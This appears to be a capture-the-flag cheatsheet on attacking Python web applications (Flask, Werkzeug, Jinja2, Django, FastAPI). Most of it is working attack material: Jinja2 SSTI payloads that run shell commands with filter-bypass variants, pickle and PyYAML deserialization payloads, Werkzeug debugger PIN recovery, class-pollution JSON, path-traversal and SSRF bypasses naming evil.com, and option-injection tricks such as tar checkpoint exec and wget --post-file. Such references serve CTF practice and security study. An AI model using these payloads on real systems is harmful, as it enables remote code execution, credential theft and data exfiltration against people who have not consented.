# Python / Flask / Django tricks — CTF cheatsheet

Scripts: [flask_session.py](../../../scripts/flask_session.py) · [werkzeug_pin.py](../../../scripts/werkzeug_pin.py).
Related: [ssti.md](ssti.md) · [deserialization.md](deserialization.md) · [jail escapes](../../webctf/ctf-jail-escape-cheatsheet.md).

## 1. Flask session cookie

Signed, **not encrypted**. Anyone can read it; forging needs `SECRET_KEY`.

```bash
python3 scripts/flask_session.py decode '<cookie>'
python3 scripts/flask_session.py crack  '<cookie>' -w ~/SecLists/Passwords/Common-Credentials/10k-most-common.txt
python3 scripts/flask_session.py sign   '{"user":"admin","is_admin":true}' -k '<SECRET_KEY>'
```

Where the key leaks: source (`app.secret_key = "dev"`), `.env`, `/proc/self/environ`, `config.py`, `{{config}}` via SSTI,
format-string leak (§4), debug traceback, git history, `os.urandom` called at import but app runs with several workers
(each has its own key → retry), key derived from time/PID (brute it).

## 2. Werkzeug debugger (`debug=True`)

- `/console` or any traceback page → interactive Python, protected by a PIN.
- PIN is derived from files you can read with an LFI:

```bash
python3 scripts/werkzeug_pin.py <user> <path/to/flask/app.py> <mac> <machine-id> '<first line of /proc/self/cgroup>'
```

| Value | Read |
|---|---|
| user | `/proc/self/environ`, `/etc/passwd`, `/proc/self/status` (Uid) |
| flask path | any traceback |
| MAC | `/sys/class/net/eth0/address` |
| machine id | `/etc/machine-id`, else `/proc/sys/kernel/random/boot_id` |
| cgroup | `/proc/self/cgroup` first line (whole line on Werkzeug 3.1.x, last path segment on older) |

- Werkzeug 3.1.x serves the debugger only for `Host: localhost` / `127.0.0.1` → set the Host header or go through an SSRF.
- After the PIN: `__import__('os').popen('cat /flag*').read()`.
- Tracebacks alone leak source lines, paths, local variables.

## 3. Jinja2 SSTI one-liners (full sheet: [ssti.md](ssti.md))

```jinja
{{7*7}}  {{config}}  {{config.items()}}  {{request.environ}}
{{cycler.__init__.__globals__.os.popen('id').read()}}
{{lipsum.__globals__['os'].popen('id').read()}}
{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}
{{url_for.__globals__.os.popen('id').read()}}
{{''.__class__.__mro__[1].__subclasses__()}}                         {# find Popen index #}
{{lipsum|attr('__globals__')|attr('__getitem__')('os')|attr('popen')('id')|attr('read')()}}   {# no dots/brackets #}
{{request|attr(request.args.a)}}   &a=__class__                      {# move blocked words into params #}
{{'__cla'+'ss__'}}  {{'\x5f\x5fclass\x5f\x5f'}}  {{'__ssalc__'[::-1]}}  {# blocked strings #}
{% print(config) %}  {% if lipsum.__globals__.os.popen('id').read()[0]=='u' %}1{% endif %}   {# no {{ / blind #}
```

## 4. Format-string leak

`template.format(user=obj)` with an attacker-controlled template:

```
{user.__class__.__init__.__globals__}
{user.__class__.__init__.__globals__[app].config}
{user.__init__.__globals__[os].environ}
{0.__class__.__base__.__subclasses__}
```

Read-only (no calls), but enough for `SECRET_KEY`, DB passwords, the flag in env. Same idea in f-string eval and `%`-format with dicts.

## 5. Class pollution (Python's prototype pollution)

Recursive merge / `setattr` over attacker JSON:

```json
{"__class__":{"__init__":{"__globals__":{"app":{"secret_key":"x"}}}}}
{"__init__":{"__globals__":{"app":{"config":{"SECRET_KEY":"x"}}}}}
```

Targets: `app.secret_key`, `app.config`, `os.environ` (`PATH`, `LD_PRELOAD`), `subprocess.os.environ`, `app.jinja_env` options,
`app._static_folder = "/"` → read any file from `/static/…`, `__kwdefaults__` of a function.

## 6. Deserialization

```python
import pickle, os, base64
class P:
    def __reduce__(self): return (os.system, ("id > /tmp/x",))
print(base64.b64encode(pickle.dumps(P())))
```

- No output channel → `(eval, ("__import__('os').popen('cat /flag').read()",))` returned as the object, or a reverse shell.
- Restricted `find_class` → reach `builtins` through an allowed module's attributes; hand-write opcodes (`pickletools.dis` to debug).
- Also pickle underneath: `joblib`, `numpy.load(allow_pickle=True)`, `torch.load`, `pandas.read_pickle`, `shelve`, Flask-Caching / Flask-Session with redis or filesystem backends, Celery pickle serializer.
- YAML: `yaml.load(x)` with `Loader=yaml.Loader` / `UnsafeLoader`, or PyYAML < 5.1 default:

```yaml
!!python/object/apply:os.system ["id"]
!!python/object/new:subprocess.check_output [["id"]]
!!python/object/new:type {args: ["z", !!python/tuple [], {"extend": !!python/name:exec }], listitems: "__import__('os').system('id')"}
```

- `jsonpickle.decode`, `marshal.loads`, `eval(repr)`-style "safe" parsers, `ast.literal_eval` (safe; DoS only).

## 7. Paths and files

- `os.path.join("/app/uploads", user)` → `user="/etc/passwd"` wins (absolute path resets). Same for `pathlib.Path(base) / user`.
- `open(base + name)` with `name="../../flag"`; `secure_filename()` strips `/` and `..` but returns `""` for `"../"`-only names.
- `send_file(user_path)` unsafe; `send_from_directory` safe (uses `safe_join`).
- `zipfile.extractall` is safe against `..` on modern Python, but **symlinks** in tar/zip → read any file; `tarfile.extractall` without `filter=` on Python < 3.12/3.14 defaults → path traversal + symlinks.
- `shutil.unpack_archive`, `zipfile` + manual `open(os.path.join(dest, name))` → zip slip.
- Useful reads: `/proc/self/environ`, `/proc/self/cmdline`, `/proc/self/cwd/app.py`, `/proc/self/maps`, `/proc/self/fd/N`, `/app/__pycache__/*.pyc`.
- Write primitives → overwrite a template, `__init__.py`, a `.pth` file in site-packages, or `~/.ssh/authorized_keys`.

## 8. Unicode and type tricks

| Code | Bypass |
|---|---|
| `x.upper() == "ADMIN"` | `"admın".upper()`: `ı` (U+0131) → `I` |
| `x.lower() == "k…"` | `K` (U+212A Kelvin) `.lower()` → `k` |
| `"ß".upper()` → `"SS"`, `"ſ".upper()` → `"S"`, `"ﬁ".upper()` → `"FI"` | length changes, filter then normalise |
| `unicodedata.normalize("NFKC", x)` after a filter | fullwidth `＜script＞`, `．．／`, `ⓐ`, `℀` expand to ASCII |
| `x.isdigit()` then `int(x)` | `"²"` is a digit but `int` fails; `int("١٢٣") == 123`; `int("1_000")`, `int(" 12\n")` |
| `request.json["x"]` assumed `str` | send list/dict/bool/null: `"a" in ["a"]`, `len({})`, `x == None` |
| `request.args.get("id")` vs `getlist` vs `request.values` | parameter pollution, GET vs POST precedence |
| `if user_input in ALLOWED_STRING` | substring check on a string, not a list |
| `re.match` (anchors at start only) | append payload; `$` matches before trailing `\n` → use `%0a`; `re.DOTALL` missing |
| `float("nan")`, `float("inf")`, `-0.0`, `1e400` | break price/amount logic: `nan` fails every comparison |

## 9. URL / SSRF parsing

- `urlparse(u).hostname` vs what `requests` connects to: `http://allowed.com@evil.com/`, `http://evil.com#@allowed.com`, `http://evil.com\@allowed.com`.
- Blocklist on scheme/host bypassed by a leading space/control char (`" http://127.0.0.1"`, urllib CVE-2023-24329).
- `requests` follows redirects → host the redirect on [exfil_server.py](../../../scripts/exfil_server.py) `/r?to=http://127.0.0.1:…`.
- Localhost spellings: `127.1`, `0`, `0.0.0.0`, `2130706433`, `0x7f000001`, `[::1]`, `[::ffff:127.0.0.1]`, `localtest.me`, DNS rebinding.
- More: [ssrf.md](ssrf.md).

## 10. ORM and SQL

- Django `Model.objects.filter(**request.GET.dict())` → leak any field char by char: `?password__startswith=a`, `?user__password__regex=^a`, relation hops `author__user__password__startswith`.
- Django `order_by(user)`, `values(user)`, `extra()`, `RawSQL`, JSONField key lookups → injection in old versions (search the version).
- SQLAlchemy `text(f"… {x}")`, `.filter(f"…")`, `.order_by(text(x))`; `filter_by(**json)` → operator-free but column control.
- f-string SQL in `sqlite3` → [sql-injection.md](sql-injection.md); SQLite: `ATTACH DATABASE '/app/x.py' AS x` writes files.

## 11. Command execution edges

- `subprocess.run(cmd, shell=True)`, `os.system`, `os.popen` → [command-injection.md](command-injection.md).
- List args without shell → **option injection**: `curl -o /app/templates/x.html http://…`, `tar --checkpoint=1 --checkpoint-action=exec=sh`, `git --upload-pack=…`, `zip -TT 'sh #'`, `find -exec`, `wget --post-file`, `ffmpeg -i concat:…`, `pip install http://…`.
- `eval`/`exec` on user input → jail sheet. Quick: `__import__('os').popen('id').read()`, `().__class__.__base__.__subclasses__()`, `breakpoint()`, `help()`.
- Environment control → `PYTHONPATH`, `PYTHONSTARTUP`, `PYTHONWARNINGS=all:0:antigravity.x:0:0` + `BROWSER=sh -c 'id' %s`, `LD_PRELOAD`.

## 12. Django / FastAPI / others

| Stack | Look for |
|---|---|
| Django | `DEBUG=True` 404 page lists every URL; settings dump masks only names containing KEY/SECRET/PASS/TOKEN; `SECRET_KEY` → forge signed cookies, RCE if `PickleSerializer` sessions; `/admin/` |
| FastAPI / Starlette | `/docs`, `/openapi.json` list hidden routes; Pydantic coerces types (`"1"` ↔ `1`, extra fields ignored unless forbidden → mass assignment) |
| aiohttp | static route with `follow_symlinks=True` → `/static/../../etc/passwd` (CVE-2024-23334, < 3.9.2) |
| Tornado / Bottle / web.py | template injection in each engine; Bottle `request.forms` latin-1 decoding quirks |
| gunicorn / uvicorn behind a proxy | smuggling, header normalisation (`_` vs `-` in header names) → [request-smuggling.md](request-smuggling.md) |
| Celery / Redis / RQ reachable via SSRF | pickle task injection → RCE |
